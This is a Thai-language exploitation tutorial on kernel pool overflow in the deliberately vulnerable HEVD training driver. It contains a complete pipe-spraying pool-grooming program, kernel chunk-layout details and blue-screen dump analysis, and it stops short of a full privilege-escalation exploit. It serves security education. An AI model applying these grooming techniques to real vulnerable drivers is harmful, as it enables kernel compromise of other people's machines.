---
title: "HEVD: Pool Overflow และ Pool Grooming"
order: 45
draft: true
description: Heap Overflow ฉบับ Kernel เขียนล้นง่าย แต่ทำให้ล้นไปโดนของที่ต้องการยากกว่ามาก มาฝึกจัด pool ด้วย pipe วัดผลกันจริง ๆ แล้วดูว่าพลาดแล้วเครื่องตายยังไง
credit:
  title: HackSys Extreme Vulnerable Driver
  url: https://github.com/hacksysteam/HackSysExtremeVulnerableDriver
  author: HackSys Team
cover: /images/pwnbook/windows/kernel-data-only/hevd-pool-overflow/groom.png
downloads:
  - name: win-hevd-pool-grooming.zip
    url: /downloads/pwnbook/windows/win-hevd-pool-grooming.zip
author:
  name: Vicxyle
  url: https://github.com/accuratelyzVicxyle
---

> โจทย์ในบทนี้มาจาก [HackSys Extreme Vulnerable Driver (HEVD)](https://github.com/hacksysteam/HackSysExtremeVulnerableDriver) ของ [HackSys Team](https://hacksys.io/) ครับ

# บทนำ

ในฝั่ง User เราทำ [Heap Overflow](/pwnbook/windows/heap-based/heap-overflow/) กันไปแล้ว เขียนล้น chunk ของตัวเองไปทับ function pointer ของ chunk ข้าง ๆ ง่าย ๆ แค่นั้น

`Pool Overflow` คือเรื่องเดียวกันใน `Kernel` ครับ และ ตัวบัคก็ง่ายพอ ๆ กัน แต่ส่วนที่ยากคือคำถามนี้

> 🤔 "chunk ข้าง ๆ เราคืออะไร ?"

ในโปรแกรมฝั่ง User Heap เป็นของเราคนเดียว แต่ pool เป็นของ **ทั้งเครื่อง** `Driver` ทุกตัว และ `Kernel` เองขอ และ คืน memory อยู่ตลอดเวลา ถ้าเขียนล้นไปโดนของใครก็ไม่รู้ ผลลัพธ์มีอย่างเดียวคือ **จอฟ้า**

เพราะฉะนั้นแล้วหัวใจของบัคประเภทนี้ไม่ใช่การเขียนล้น แต่คือการ **จัด pool ให้ของที่เราต้องการมาอยู่ข้าง ๆ** ก่อน ซึ่งเรียกว่า **`Pool Grooming`** (หรือ Pool Feng Shui)

> [!IMPORTANT] บทนี้ไม่ได้จบที่ SYSTEM
> ผมบอกไว้ก่อนเลยครับว่าบทนี้ **ไม่มี exploit ที่ได้ `SYSTEM`** ผมจัด pool และ วัดผลได้จริง แต่พอถึงขั้นเขียนล้น ผมทำให้มันไปโดนเป้าหมายบนเครื่อง Lab นี้ไม่สำเร็จ และ ทำเครื่องจอฟ้าไป 4 รอบ ท้ายบทผมจะเล่าว่าติดตรงไหน เพราะอะไร และ คนที่ทำสำเร็จเขาทำกันยังไง ส่วนที่เป็นของผมเองทุกตัวเลขมาจากการรันจริง ส่วนที่มาจากงานของคนอื่นผมจะบอกไว้ชัด ๆ

----
# ช่องโหว่

`IOCTL` รหัส `0x22204B` ไปจบที่ function `TriggerBufferOverflowNonPagedPoolNx` ครับ ตัดเฉพาะส่วนสำคัญมาให้ดู

```asm title="HEVD!TriggerBufferOverflowNonPagedPoolNx" {1,2,3,4,5,7,8,9,10}
00000001`400861cc 41b84861636b    mov     r8d,6B636148h
00000001`400861d2 41bdf0010000    mov     r13d,1F0h
00000001`400861d8 418bd5          mov     edx,r13d
00000001`400861db 418d4d10        lea     ecx,[r13+10h]
00000001`400861df ff1553bef7ff    call    qword ptr [HEVD!_imp_ExAllocatePoolWithTag]
...
00000001`400862e1 4d8bc6          mov     r8,r14
00000001`400862e4 488bd6          mov     rdx,rsi
00000001`400862e7 488bcf          mov     rcx,rdi
00000001`400862ea e8d1aef7ff      call    HEVD!memcpy
```

แปลงกลับเป็น C ได้ประมาณนี้

```c {1,3}
KernelBuffer = ExAllocatePoolWithTag(NonPagedPoolNx, 0x1F0, 'kcaH');    // [1] ecx = 0x200, edx = 0x1F0
ProbeForRead(UserBuffer, 0x1F0, 1);
RtlCopyMemory(KernelBuffer, UserBuffer, Size);                          // [2] Size มาจากเรา
ExFreePoolWithTag(KernelBuffer, 'kcaH');
```

- `[1]` จอง `0x1F0` byte จาก `NonPagedPoolNx` (pool type `0x200`) ติด tag `Hack`
- `[2]` copy ข้อมูลของเราลงไป **ตามขนาดที่เราบอก** (`r14` คือ `InputBufferLength`) ไม่เทียบกับ `0x1F0` เลย

ส่ง `Size` มากกว่า `0x1F0` เมื่อไหร่ ก็เขียนล้นออกไปนอก chunk ครับ บัคง่าย ๆ แบบเดียวกับ [HEVD Stack Buffer Overflow](/pwnbook/windows/kernel-stack-based/hevd-stack-buffer-overflow/) เปลี่ยนแค่ที่อยู่ของ buffer จาก Stack เป็น pool

แต่บน Stack เรารู้แน่นอนว่าถัดจาก buffer คือ return address ส่วนใน pool ถัดจาก buffer คืออะไร ?

# ถัดจาก chunk ของเราคืออะไร

เรามีเครื่องมือดูอยู่แล้วครับ บัค [Memory Disclosure](/pwnbook/windows/kernel-data-only/hevd-memory-disclosure/) (`0x22204F`) จอง chunk ใน `NonPagedPoolNx` เหมือนกัน แล้ว **อ่านเลย** ออกไปตามขนาดที่เราขอ เราเลยใช้มันส่องดูเพื่อนบ้านได้โดยไม่ต้องเขียนอะไรเลย

แต่ถ้าส่องตอนนี้ก็จะเจอของใครก็ไม่รู้ เราต้องเอา **ของของเรา** ไปวางไว้ก่อน

## วัตถุดิบ: pipe

ของที่จะเอามาถม pool ต้องมีคุณสมบัติ 4 ข้อ

1. อยู่ใน pool ชนิดเดียวกับเป้าหมาย (`NonPagedPoolNx`)
2. **กำหนดขนาดได้** ให้เท่ากับ chunk ที่มีบัค
3. สร้างได้เยอะ ๆ จาก User Mode และ **free ทีละตัวได้ตามสั่ง**
4. ถ้าใส่ข้อมูลของเราลงไปได้ด้วยยิ่งดี

ของที่ครบทุกข้อ และ คนใช้กันมากที่สุดคือ **anonymous pipe** ครับ (เราใช้มันไปแล้วรอบหนึ่งในบท [HEVD Use After Free](/pwnbook/windows/kernel-stack-based/hevd-use-after-free/))

```c
CreatePipe(&rd, &wr, NULL, 0x1000);
WriteFile(wr, data, 0x1C8, &n, NULL);     // ข้อมูลค้างอยู่ใน pipe = 1 chunk ใน NonPagedPoolNx
ReadFile(rd, data, 0x1C8, &n, NULL);      // อ่านออกจนหมด = chunk นั้นถูก free
```

ทุกครั้งที่เขียนข้อมูลลง pipe แล้วยังไม่มีใครอ่าน `Driver` ของ pipe (`npfs.sys`) จะจอง chunk ติด tag **`NpFr`** เก็บข้อมูลนั้นไว้ โดยมี header ของมันเองนำหน้า `0x30` byte

```stack title="chunk ของ pipe (tag NpFr)"
+0x00 | Flink | linked list ของข้อมูลที่ค้างอยู่ใน pipe นี้
+0x08 | Blink |
+0x10 | Irp |
+0x18 | SecurityContext |
+0x20 | EntryType | `0` = ข้อมูลอยู่ต่อท้าย header นี้
+0x24 | QuotaInEntry |
+0x28 | DataSize | ข้อมูลยาวเท่าไหร่
* +0x30 | ข้อมูลของเรา | ยาวตามที่ `WriteFile`
```

struct นี้ไม่มีใน symbol ของ Microsoft ครับ ชื่อ field มาจากงาน reverse ของคนอื่น (ดูอ้างอิงท้ายบท) แต่ค่าของมันเดี๋ยวเราจะได้เห็นด้วยตาตัวเอง

เพราะฉะนั้นแล้วถ้าอยากได้ chunk ขนาด `0x1F8` (เท่ากับ `KernelBuffer` ของบัค Memory Disclosure) ก็เขียนข้อมูล `0x1F8 - 0x30` = **`0x1C8`** byte

# Pool Grooming

แผนมี 3 ขั้นครับ

```memory
id: groom
title: จัด pool ด้วย pipe
caption: เริ่มจาก pool ที่มีของใครก็ไม่รู้ปนกันอยู่
[NonPagedPoolNx]
slot 0 | ของคนอื่น |
slot 1 | ว่าง |
slot 2 | ของคนอื่น |
slot 3 | ว่าง |
slot 4 | ว่าง |
slot 5 | ว่าง |
slot 6 | ว่าง |
--- [1] spray : เขียนข้อมูล `0x1C8` byte ลง pipe หลายพันตัว รูเก่า ๆ ถูกอุดหมด แล้ว chunk ใหม่ก็เริ่มเรียงติดกัน
slot 1 = pipe 0 #blue
slot 3 = pipe 1 #blue
slot 4 = pipe 2 #blue
slot 5 = pipe 3 #blue
slot 6 = pipe 4 #blue
--- [2] เจาะรู : อ่านข้อมูลออกจาก pipe ตัวเว้นตัว ได้รูขนาด `0x1F8` ที่ขนาบด้วย pipe ของเราทั้ง 2 ข้าง
slot 5 = (รู) | free #dim
--- [3] trigger : `HEVD` ขอ `KernelBuffer` ขนาด `0x1F8` allocator หยิบรูที่พอดีให้
slot 5 = KernelBuffer ของ HEVD | #gold
slot 6 = pipe 4 | เพื่อนบ้านที่เรารู้จัก #green
```

`groom.c` ทำตามนี้ แล้วใช้ Memory Disclosure อ่านเลยออกไปดูว่า chunk ถัดไปเป็นของ pipe ตัวไหน (ผมเขียนเลข pipe ไว้ในข้อมูลของแต่ละตัว) มัน **ไม่เขียนทับอะไรเลย** รันได้ไม่ต้องกลัวจอฟ้าครับ

```c title="groom.c" {41,49,53,59,60}
// groom.c : จัด pool ด้วย pipe แล้วดูว่า KernelBuffer ของ HEVD ไปตกที่ไหน (อ่านอย่างเดียว ไม่มีการเขียนทับ)
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>

#define IOCTL_MEMORY_DISCLOSURE 0x22204F        // KernelBuffer 0x1f8 byte ใน NonPagedPoolNx
#define NPIPE  4000
#define NFLUSH 6000

typedef unsigned long long u64;

HANDLE hevd, rd[NPIPE], wr[NPIPE], frd[NFLUSH], fwr[NFLUSH];
int    nflush;
char   data[0x400];

// chunk เล็ก ๆ ที่ free ทีละ 64 ตัว เพื่อดันให้ chunk ที่รอ free อยู่ถูก free จริง
void flush(void) {
    DWORD n;
    int k;
    for (k = 0; k < 64 && nflush < NFLUSH; k++, nflush += 2)
        ReadFile(frd[nflush], data, 0x80, &n, NULL);
}

int main(int argc, char **argv) {
    int    warm = argc > 1 ? atoi(argv[1]) : 0, rounds = argc > 2 ? atoi(argv[2]) : 12, i, j;
    DWORD  n, ret, t0;
    u64   *out = VirtualAlloc(NULL, 0x1000, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

    hevd = CreateFileA("\\\\.\\HackSysExtremeVulnerableDriver", GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (hevd == INVALID_HANDLE_VALUE) { puts("[-] open failed"); return 1; }
    SetThreadAffinityMask(GetCurrentThread(), 1);               // อยู่บน CPU ตัวเดียวตลอด

    memset(data, 'F', sizeof(data));
    for (i = 0; i < NFLUSH; i++) { CreatePipe(&frd[i], &fwr[i], NULL, 0x1000); WriteFile(fwr[i], data, 0x80, &n, NULL); }
    for (i = 0; i < NPIPE; i++) CreatePipe(&rd[i], &wr[i], NULL, 0x1000);

    // [0] warm up : ขอ และ คืน chunk ขนาดนี้ซ้ำ ๆ
    t0 = GetTickCount();
    while (GetTickCount() - t0 < (DWORD)warm * 1000) {
        for (i = 0; i < 1000; i++) WriteFile(wr[i], data, 0x1c8, &n, NULL);
        for (i = 0; i < 1000; i++) ReadFile(rd[i], data, 0x1c8, &n, NULL);
        Sleep(20);
    }

    // [1] spray : ข้อมูล 0x1c8 + header ของ pipe 0x30 = 0x1f8 เท่ากับ KernelBuffer
    for (i = 0; i < NPIPE; i++) {
        for (j = 0; j < 0x1c8; j += 8) { memcpy(data + j, "PIPE", 4); memcpy(data + j + 4, &i, 4); }
        WriteFile(wr[i], data, 0x1c8, &n, NULL);
    }

    // [2] เจาะรู : อ่านข้อมูลออกจาก pipe เว้น pipe = free เว้น chunk
    for (i = NPIPE - 2; i >= NPIPE / 2; i -= 2) ReadFile(rd[i], data, 0x1c8, &n, NULL);
    flush();

    // [3] ให้ HEVD ขอ KernelBuffer แล้วอ่านเลยไปดูว่า chunk ถัดไปเป็นของใคร
    printf("warm up %2d s :", warm);
    for (j = 0; j < rounds; j++) {
        DeviceIoControl(hevd, IOCTL_MEMORY_DISCLOSURE, NULL, 0, out, 0x1f8 + 0x60, &ret, NULL);
        if ((out[0x210 / 8] >> 32) == 0x7246704e) printf(" %d", (int)(out[0x250 / 8] >> 32));    // tag "NpFr"
        else printf(" ?");
        flush();
    }
    printf("\n");

    // [4] chunk ถัดไปของรอบสุดท้าย (offset นับจากต้น KernelBuffer)
    printf("  +0x200 VS header    %016llx %016llx\n", out[0x200 / 8], out[0x208 / 8]);
    printf("  +0x210 pool header  %016llx %016llx\n", out[0x210 / 8], out[0x218 / 8]);
    printf("  +0x220 Flink        %016llx\n", out[0x220 / 8]);
    printf("  +0x228 Blink        %016llx\n", out[0x228 / 8]);
    printf("  +0x230 Irp          %016llx\n", out[0x230 / 8]);
    printf("  +0x240 EntryType    %lx   QuotaInEntry %lx\n", (DWORD)out[0x240 / 8], (DWORD)(out[0x240 / 8] >> 32));
    printf("  +0x248 DataSize     %lx\n", (DWORD)out[0x248 / 8]);
    printf("  +0x250 data         %.4s %d\n", (char *)&out[0x250 / 8], (int)(out[0x250 / 8] >> 32));
    return 0;
}
```

```bash title="x64 Native Tools Command Prompt"
cl groom.c /Fe:groom.exe
groom.exe <วินาทีที่ warm up> <จำนวนรอบ>
```

## ลองครั้งแรก

```text title="cmd" {2}
C:\pwn\po> groom.exe 0 12
warm up  0 s : 3977 3991 3907 3921 3935 3949 3963 3837 3851 3865 3879 3893
  +0x200 VS header    95c58457b29d33b4 ffffe489000000b7
  +0x210 pool header  7246704e0a210000 bd6acbf54901ca5f
  +0x220 Flink        ffffaa8fe1d246f8
  +0x228 Blink        ffffaa8fe1d246f8
  +0x230 Irp          0000000000000000
  +0x240 EntryType    0   QuotaInEntry 1c8
  +0x248 DataSize     1c8
  +0x250 data         PIPE 3893
```

**ได้ผลครับ** ^^ ทั้ง 12 รอบ chunk ที่อยู่ถัดจาก `KernelBuffer` ของ `HEVD` เป็น pipe ของเราทุกครั้ง (ถ้าไม่ใช่ โปรแกรมจะพิมพ์ `?`) จากที่ไม่รู้อะไรเลยว่าข้าง ๆ คืออะไร ตอนนี้เรารู้ถึงขั้นว่าเป็น pipe หมายเลขเท่าไหร่

## อ่านเพื่อนบ้าน

ส่วนล่างของผลลัพธ์คือสิ่งที่อยู่ระหว่าง buffer ของ `HEVD` กับข้อมูลของ pipe ตัวถัดไปครับ offset นับจากต้น `KernelBuffer`

```stack title="ตั้งแต่ท้าย KernelBuffer ไปจนถึงข้อมูลของ pipe ถัดไป"
+0x000 | KernelBuffer (0x1F8 byte) | ของ `HEVD`
+0x1F8 | padding 8 byte |
! +0x200 | _HEAP_VS_CHUNK_HEADER | `95c58457b29d33b4 ...` เข้ารหัสไว้
! +0x210 | _POOL_HEADER | `7246704e 0a 21 00 00` = tag `NpFr`, PoolType `0x0a`, BlockSize `0x21`
! +0x218 | ProcessBilled | `bd6acbf54901ca5f` เข้ารหัสไว้
* +0x220 | Flink / Blink | `ffffaa8fe1d246f8` ทั้งคู่
* +0x230 | Irp = 0 |
* +0x240 | EntryType = 0, QuotaInEntry = 0x1c8 |
* +0x248 | DataSize = 0x1c8 |
+ +0x250 | "PIPE" + เลข pipe | ข้อมูลที่เราเขียนไว้เอง
```

ตรงกับทุกอย่างที่เรารู้มาครับ

- `BlockSize = 0x21` หน่วยละ `0x10` byte = `0x210` = header `0x10` + ข้อมูล `0x1F8` (ปัดขึ้น) ตรงกับ chunk ที่เราตั้งใจสร้าง
- tag คือ `NpFr` (`0x7246704e`)
- `DataSize` และ `QuotaInEntry` คือ `0x1c8` ตรงกับที่ `WriteFile`
- `Flink` กับ `Blink` เท่ากัน เพราะ pipe นี้มีข้อมูลค้างอยู่ก้อนเดียว ทั้งคู่เลยชี้กลับไปที่หัว list ตัวเดียวกัน

และ มันบอกด้วยว่า **ถ้าเขียนล้นออกจาก chunk ขนาดนี้ จะโดนอะไรก่อนหลัง** : header ของ allocator (`VS header`), `_POOL_HEADER`, แล้วถึงจะเป็น field ของ pipe

> [!NOTE]
> chunk ขนาดนี้มี `_HEAP_VS_CHUNK_HEADER` นำหน้า แปลว่ามันถูกจัดการด้วย **VS allocator** (Variable Size) ของ Segment Heap ครับ ไม่ใช่ `LFH` เราคุยเรื่องนี้กันไปในบท [Introduction to Kernel Pool](/pwnbook/windows/kernel-fundamental/introduction-to-kernel-pool/) ว่า `LFH` ดูแลแค่ขนาดไม่เกิน `0x200` (รวม header) ส่วนที่ใหญ่กว่านั้นไปลง VS

# รูเดิม หรือ รูใหม่

กลับไปดูบรรทัดแรกของผลลัพธ์อีกครั้งครับ

```text
warm up  0 s : 3977 3991 3907 3921 3935 3949 3963 3837 3851 3865 3879 3893
```

12 รอบ ได้เพื่อนบ้าน **12 ตัวไม่ซ้ำกันเลย** `HEVD` free `KernelBuffer` ทุกครั้งหลังใช้ แต่รอบถัดไปกลับไม่ได้รูเดิม allocator หยิบรูใหม่ให้เรื่อย ๆ (ส่วนใหญ่ห่างกันทีละ 14 pipe)

สำหรับการส่องดูเฉย ๆ ไม่เป็นไร แต่ exploit ที่ต้องทำงานหลายขั้น **ในรูเดียวกัน** ไปต่อไม่ได้ครับ เช่น

1. อ่านเพื่อนบ้านก่อน เพื่อจดค่าใน header ที่เข้ารหัสไว้
2. เขียนล้นไปแก้ field ของเพื่อนบ้าน โดยใส่ header เดิมกลับไปให้ถูกต้อง
3. ใช้เสร็จแล้วเขียนของเดิมคืน

ถ้าขั้น 1 กับขั้น 2 อยู่คนละรู เราก็เอา header ของ chunk หนึ่งไปเขียนทับอีก chunk หนึ่ง

ผมลองหลายอย่างครับ ตรึง thread ไว้กับ CPU ตัวเดียว (`SetThreadAffinityMask`) ก็ไม่ช่วย สิ่งที่ได้ผลคือ **การอุ่นเครื่อง**: ก่อน spray ให้ขอ และ คืน chunk ขนาดนี้ซ้ำ ๆ ไปสักพัก

```text title="cmd" {2}
C:\pwn\po> groom.exe 12 12
warm up 12 s : 3919 3919 3919 3919 3919 3919 3919 3919 3919 3919 3919 3919
  +0x200 VS header    95c58456b27d7b34 ffffe48900000033
  +0x210 pool header  7246704e0a21d800 bd6acbf548a7c2df
  +0x220 Flink        ffffaa8fe252bb38
  +0x228 Blink        ffffaa8fe252bb38
  +0x230 Irp          0000000000000000
  +0x240 EntryType    0   QuotaInEntry 1c8
  +0x248 DataSize     1c8
  +0x250 data         PIPE 3919
```

![groom](/images/pwnbook/windows/kernel-data-only/hevd-pool-overflow/groom.png "ไม่ warm up : ได้รูใหม่ทุกครั้ง warm up 12 วินาที : ได้รูเดิม 12 ครั้งติด")

| warm up | เพื่อนบ้านใน 12 รอบ |
|:---|:---|
| 0 วินาที | 12 ตัวไม่ซ้ำกัน |
| 4 วินาที | ตัวเดิมทั้ง 12 รอบ |
| 8 วินาที | ตัวเดิมทั้ง 12 รอบ |
| 12 วินาที | ตัวเดิมทั้ง 12 รอบ |

(ผมเว้นช่วงให้เครื่องพักระหว่างแต่ละการทดลอง ถ้ารัน `groom.exe 0 12` ต่อจากรอบที่ warm up ทันที ผลจะยังเป็นแบบ warm อยู่ครับ)

> 🤔 "ทำไมอุ่นเครื่องแล้วพฤติกรรมเปลี่ยน ?"

พฤติกรรมนี้ตรงกับสิ่งที่ paper *Scoop the Windows 10 pool!* เรียกว่า **Dynamic Lookaside** ครับ สำหรับ chunk ขนาด `0x200` ถึง `0xF80` `Kernel` มี list พักของที่เพิ่ง free ไว้แจกซ้ำเร็ว ๆ แบบเข้าหลังออกก่อน แต่ list ของขนาดไหนจะเก็บได้กี่ตัวนั้น `Kernel` ปรับเองตามว่าขนาดนั้น **ถูกใช้บ่อยแค่ไหน** ขนาดที่ไม่มีใครใช้ list ก็แทบไม่เก็บอะไร chunk ที่ free เลยกลับเข้า allocator ตามปกติ และ รอบถัดไปก็ได้รูอื่น

พอเราขอ และ คืนขนาด `0x210` รัว ๆ สักพัก list ของขนาดนี้ก็ถูกขยาย chunk ที่ `HEVD` เพิ่ง free เลยถูกพักไว้บนสุด และ ถูกแจกกลับมาให้ `HEVD` ในรอบถัดไปทันที

ผมไม่ได้เข้าไปดู list นี้ใน `WinDbg` นะครับ (Local Kernel Debugging หยุดเครื่องดูไม่ได้) ที่บอกได้แน่ ๆ คือผลที่วัดได้ในตารางข้างบน ส่วนคำอธิบายมาจาก paper

> [!TIP]
> บทเรียนที่ผมได้จากตรงนี้คือ **อย่าเดาพฤติกรรมของ allocator ให้วัด** ครับ โปรแกรมเล็ก ๆ ที่ไม่เขียนทับอะไรอย่าง `groom.c` รันได้เป็นร้อยรอบโดยไม่เสี่ยง และ บอกได้ทันทีว่าการจัด pool ของเราได้ผลกี่เปอร์เซ็นต์ ก่อนจะลงมือเขียนล้นของจริงซึ่งพลาดครั้งเดียวคือจอฟ้า

# กับดัก: 0x1F0 กับ 0x1F8

ถึงตรงนี้ทุกอย่างดูพร้อมแล้วครับ เรารู้ว่าเพื่อนบ้านคือ pipe ตัวไหน รู้ค่าใน header ทุกตัว และ ได้รูเดิมซ้ำ ๆ ที่เหลือก็แค่เปลี่ยนจากบัคอ่านเป็นบัคเขียน

แต่ลองเทียบ 2 function นี้ดูดี ๆ

```asm {2,5}
HEVD!TriggerBufferOverflowNonPagedPoolNx:
00000001`400861d2 41bdf0010000    mov     r13d,1F0h

HEVD!TriggerMemoryDisclosureNonPagedPoolNx:
00000001`40086f4a 41bdf8010000    mov     r13d,1F8h
```

| บัค | ขอ | รวม header `0x10` | ตกอยู่ในกลุ่ม |
|:---|:---|:---|:---|
| Memory Disclosure (อ่าน) | `0x1F8` | `0x208` ปัดเป็น `0x210` | มากกว่า `0x200` : VS allocator เสมอ |
| Pool Overflow (เขียน) | **`0x1F0`** | **`0x200`** | ไม่เกิน `0x200` : `LFH` หรือ VS แล้วแต่ว่าขนาดนี้ถูกขอบ่อยแค่ไหน |

ต่างกันแค่ 8 byte แต่ตกคนละฝั่งของเส้นแบ่ง `0x200` พอดี และ ต่อให้ลงที่ VS เหมือนกัน มันก็เป็น chunk คนละขนาด ผลคือ chunk 2 ขนาดนี้ **ไม่ใช้รูร่วมกัน** รูขนาด `0x210` ที่เราอุตส่าห์จัดไว้ และ ส่องดูได้ด้วยบัคอ่าน ไม่ใช่ที่ที่ buffer ของบัคเขียนจะไปลง

ผมยืนยันด้วยการทดลองครับ ส่งข้อมูลที่มีเครื่องหมายเฉพาะผ่านบัคเขียน **แบบไม่ล้น** (`HEVD` free buffer นั้นทันที แต่ข้อมูลยังค้างอยู่ใน memory) แล้วใช้บัคอ่านกวาดหาเครื่องหมายนั้นในระยะ `0x1400` byte ถัดจากรูที่จัดไว้ ทำ 6 รอบ **ไม่เจอเลยสักรอบ** ทั้งที่บัคอ่านยังได้เพื่อนบ้านตัวเดิมทุกรอบ

เพราะฉะนั้นแล้วบน build นี้ผมมี 2 อย่างที่เข้ากันไม่ได้

| | ขนาด `0x210` (pipe `0x1C8`) | ขนาด `0x200` (pipe `0x1C0`) |
|:---|:---|:---|
| ส่องเพื่อนบ้านได้ | ✅ (Memory Disclosure) | ❌ |
| เขียนล้นได้ | ❌ | ✅ (Pool Overflow) |

ฝั่งที่เขียนได้ ผม **มองไม่เห็น** ว่ากำลังจะเขียนทับอะไร

`HEVD` มีบัคคู่นี้อีกชุดหนึ่งสำหรับ `NonPagedPool` แบบเก่า (`0x22200F` และ `0x22203F`) ครับ แต่ chunk ของ pipe อยู่ใน `NonPagedPoolNx` ผมยังหาของที่จะเอาไป spray ข้าง ๆ buffer ของชุดนั้นไม่ได้ และ การลองส่องด้วยบัคอ่านของชุดนั้นก็จบที่จอฟ้ารอบที่ 4 ข้างล่าง

# เมื่อเขียนล้นแบบมองไม่เห็น

ก่อนจะเจอสาเหตุข้างบน ผมสั่งเขียนล้นไปหลายรอบครับ โดยเชื่อว่า buffer อยู่ในรูที่จัดไว้ และ ใส่ header ที่อ่านมาจากเพื่อนบ้านในรูนั้นกลับไปด้วย แต่ buffer จริง ๆ ไปอยู่ที่อื่น ผลคือจอฟ้า และ การไปอ่านว่าตายเพราะอะไร สอนอะไรได้เยอะกว่าที่คิด

> [!WARNING]
> ถ้าจะลองเอง ทำใน VM ที่มี snapshot เท่านั้นนะครับ pool เป็นของทั้งเครื่อง เขียนล้นพลาด 1 ครั้งอาจไปทับข้อมูลของ filesystem ที่กำลังจะถูกเขียนลง disk ได้

## จอฟ้าแบบที่ 1: list พัง (0x139)

```text title="WinDbg (minidump)" {2,5,9,10,22}
Bugcheck code 00000139
Arguments 00000000`00000003 fffff609`007a1990 fffff609`007a18e8 00000000`00000000

Npfs+0x1141b:
fffff800`4799141b cd29            int     29h

Child-SP          RetAddr           Call Site
fffff609`007a1b20 fffff800`4799120a Npfs+0x1141b
fffff609`007a1b60 fffff800`4798ee41 Npfs+0x1120a
fffff609`007a1bc0 fffff800`4798ed67 Npfs+0xee41
fffff609`007a1c70 fffff800`4183e8f5 Npfs+0xed67
fffff609`007a1ca0 fffff800`41565426 nt!IofCallDriver+0x55
fffff609`007a1d40 fffff800`41caa016 nt!IofCallDriver+0x55
fffff609`007a1d80 fffff800`41ce3360 nt!IopCloseFile+0x3c6
fffff609`007a1e10 fffff800`41ce31e8 nt!ObpDecrementHandleCount+0xd0
fffff609`007a1ec0 fffff800`41ce3075 nt!ObCloseHandleTableEntry+0xe8
fffff609`007a1f80 fffff800`41cc2ffd nt!ExSweepHandleTable+0xd5
fffff609`007a2030 fffff800`41cc0c03 nt!ObKillProcess+0x35
fffff609`007a2060 fffff800`41d1d7c2 nt!PspRundownSingleProcess+0x1ff
fffff609`007a20f0 fffff800`41d99ca8 nt!PspExitThread+0x606

ExceptionCode: c0000409 (Security check failure or stack buffer overrun)
Subcode: 0x3 FAST_FAIL_CORRUPT_LIST_ENTRY
```

อ่าน Call Stack จากล่างขึ้นบนได้เลยครับ

1. Process ของผมกำลังปิดตัว (`PspExitThread`)
2. `Kernel` ไล่ปิด handle ทุกตัวในตาราง (`ExSweepHandleTable` ตารางเดียวกับในบท [Object Manager และ Handle](/pwnbook/windows/internals/object-manager-and-handles/))
3. handle ของ pipe ถูกปิด `I/O Manager` ส่ง `IRP` ไปให้ `npfs.sys` (`IopCloseFile` → `IofCallDriver`)
4. `npfs.sys` จะถอดข้อมูลที่ค้างอยู่ออกจาก linked list แล้วเจอว่า `Flink` / `Blink` ไม่สมเหตุสมผล
5. มันเรียก `int 29h` (`__fastfail`) พร้อมรหัส `3` = `FAST_FAIL_CORRUPT_LIST_ENTRY` → bugcheck `0x139` (`KERNEL_SECURITY_CHECK_FAILURE`)

การเขียนล้นของผม **ไปโดน pipe ตัวหนึ่งจริง ๆ** ครับ แต่ไม่ใช่ตัวที่ตั้งใจ `Flink` / `Blink` ของมันเลยถูกทับด้วยค่าของ pipe อีกตัว และ เครื่องไม่ได้ตายตอนเขียน มันตาย **ทีหลัง** ตอนมีคนมาใช้ของที่พังไปแล้ว

นี่คือการตรวจแบบเดียวกับ Safe Unlinking ของ Heap ฝั่ง User ที่ทำให้ท่า unlink คลาสสิกตายไป ก่อนจะถอด entry ออกจาก list โค้ดจะเช็คก่อนเสมอ

```c
if (Entry->Flink->Blink != Entry || Entry->Blink->Flink != Entry)
    __fastfail(FAST_FAIL_CORRUPT_LIST_ENTRY);     // int 29h
```

`int 29h` คือช่อง `0x29` ของ `IDT` ที่ชี้ไปที่ `nt!KiRaiseSecurityCheckFailure` ซึ่งเราเห็นผ่านตามาแล้วในบท [Virtual Memory](/pwnbook/windows/internals/virtual-memory/)

## จอฟ้าแบบที่ 2: อ่านเลยขอบ page (0x50)

อันนี้ผมไม่ได้เขียนอะไรเลยด้วยซ้ำครับ แค่ใช้บัคอ่านของ pool เก่า ขอข้อมูลเลยออกไป `0x600` byte

```text title="WinDbg (minidump)" {2,8,9,10}
Bugcheck code 00000050
Arguments ffff9505`30764000 00000000`00000000 fffff800`68d71265 00000000`00000002

Child-SP          RetAddr           Call Site
ffff828e`33b96c38 fffff800`4cb02887 nt!KeBugCheckEx
ffff828e`33b96c40 fffff800`4ca8ab5e nt!MiSystemFault+0xa07
ffff828e`33b96d40 fffff800`4cc55a56 nt!MmAccessFault+0x2ee
ffff828e`33b96ee0 fffff800`68d71265 nt!KiPageFault+0x356
ffff828e`33b97078 fffff800`68df6e55 HEVD!memcpy+0xa5
ffff828e`33b97080 fffff800`68df6cde HEVD!TriggerMemoryDisclosureNonPagedPool+0x171
ffff828e`33b970c0 fffff800`68df556b HEVD!MemoryDisclosureNonPagedPoolIoctlHandler+0x1a
ffff828e`33b970f0 fffff800`4ca4f8f5 HEVD!IrpDeviceIoCtlHandler+0x4f3
ffff828e`33b97120 fffff800`4ceb9aae nt!IofCallDriver+0x55
ffff828e`33b97160 fffff800`4ceaa18d nt!IopSynchronousServiceTail+0x33e
ffff828e`33b97200 fffff800`4ceaa246 nt!IopXxxControlFile+0xc7d
ffff828e`33b97340 fffff800`4cc59be5 nt!NtDeviceIoControlFile+0x56
ffff828e`33b973b0 00007ff9`4eb20464 nt!KiSystemServiceCopyEnd+0x25
```

bugcheck `0x50` คือ `PAGE_FAULT_IN_NONPAGED_AREA` argument ตัวแรกคือ address ที่อ่านไม่ได้ : `ffff950530764000` ลงท้ายด้วย `000` พอดี

`memcpy` ของ `HEVD` อ่านไล่ไปจน **ข้ามขอบ page** แล้ว page ถัดไปไม่มี memory อยู่ครับ ใน `Kernel` ไม่มีใครมาจับ exception นี้ให้ (page fault ใน non-paged pool ถือว่าผิดปกติร้ายแรงเสมอ) เครื่องเลยตายทันที

เพราะฉะนั้นแล้ว **บัคอ่านก็ทำเครื่องตายได้** ถ้าอ่านไกลเกิน ในบท Memory Disclosure ผมเตือนไว้ว่า "อย่าโลภ" นี่คือหลักฐานครับ 555

(ของแถม: Call Stack นี้คือทางเดินของ `DeviceIoControl` ที่เราวาดไว้ในบท [I/O Manager และ Driver](/pwnbook/windows/internals/io-manager-and-drivers/) ครบทุกขั้น ตั้งแต่ `KiSystemServiceCopyEnd` จนถึง handler ของ `HEVD`)

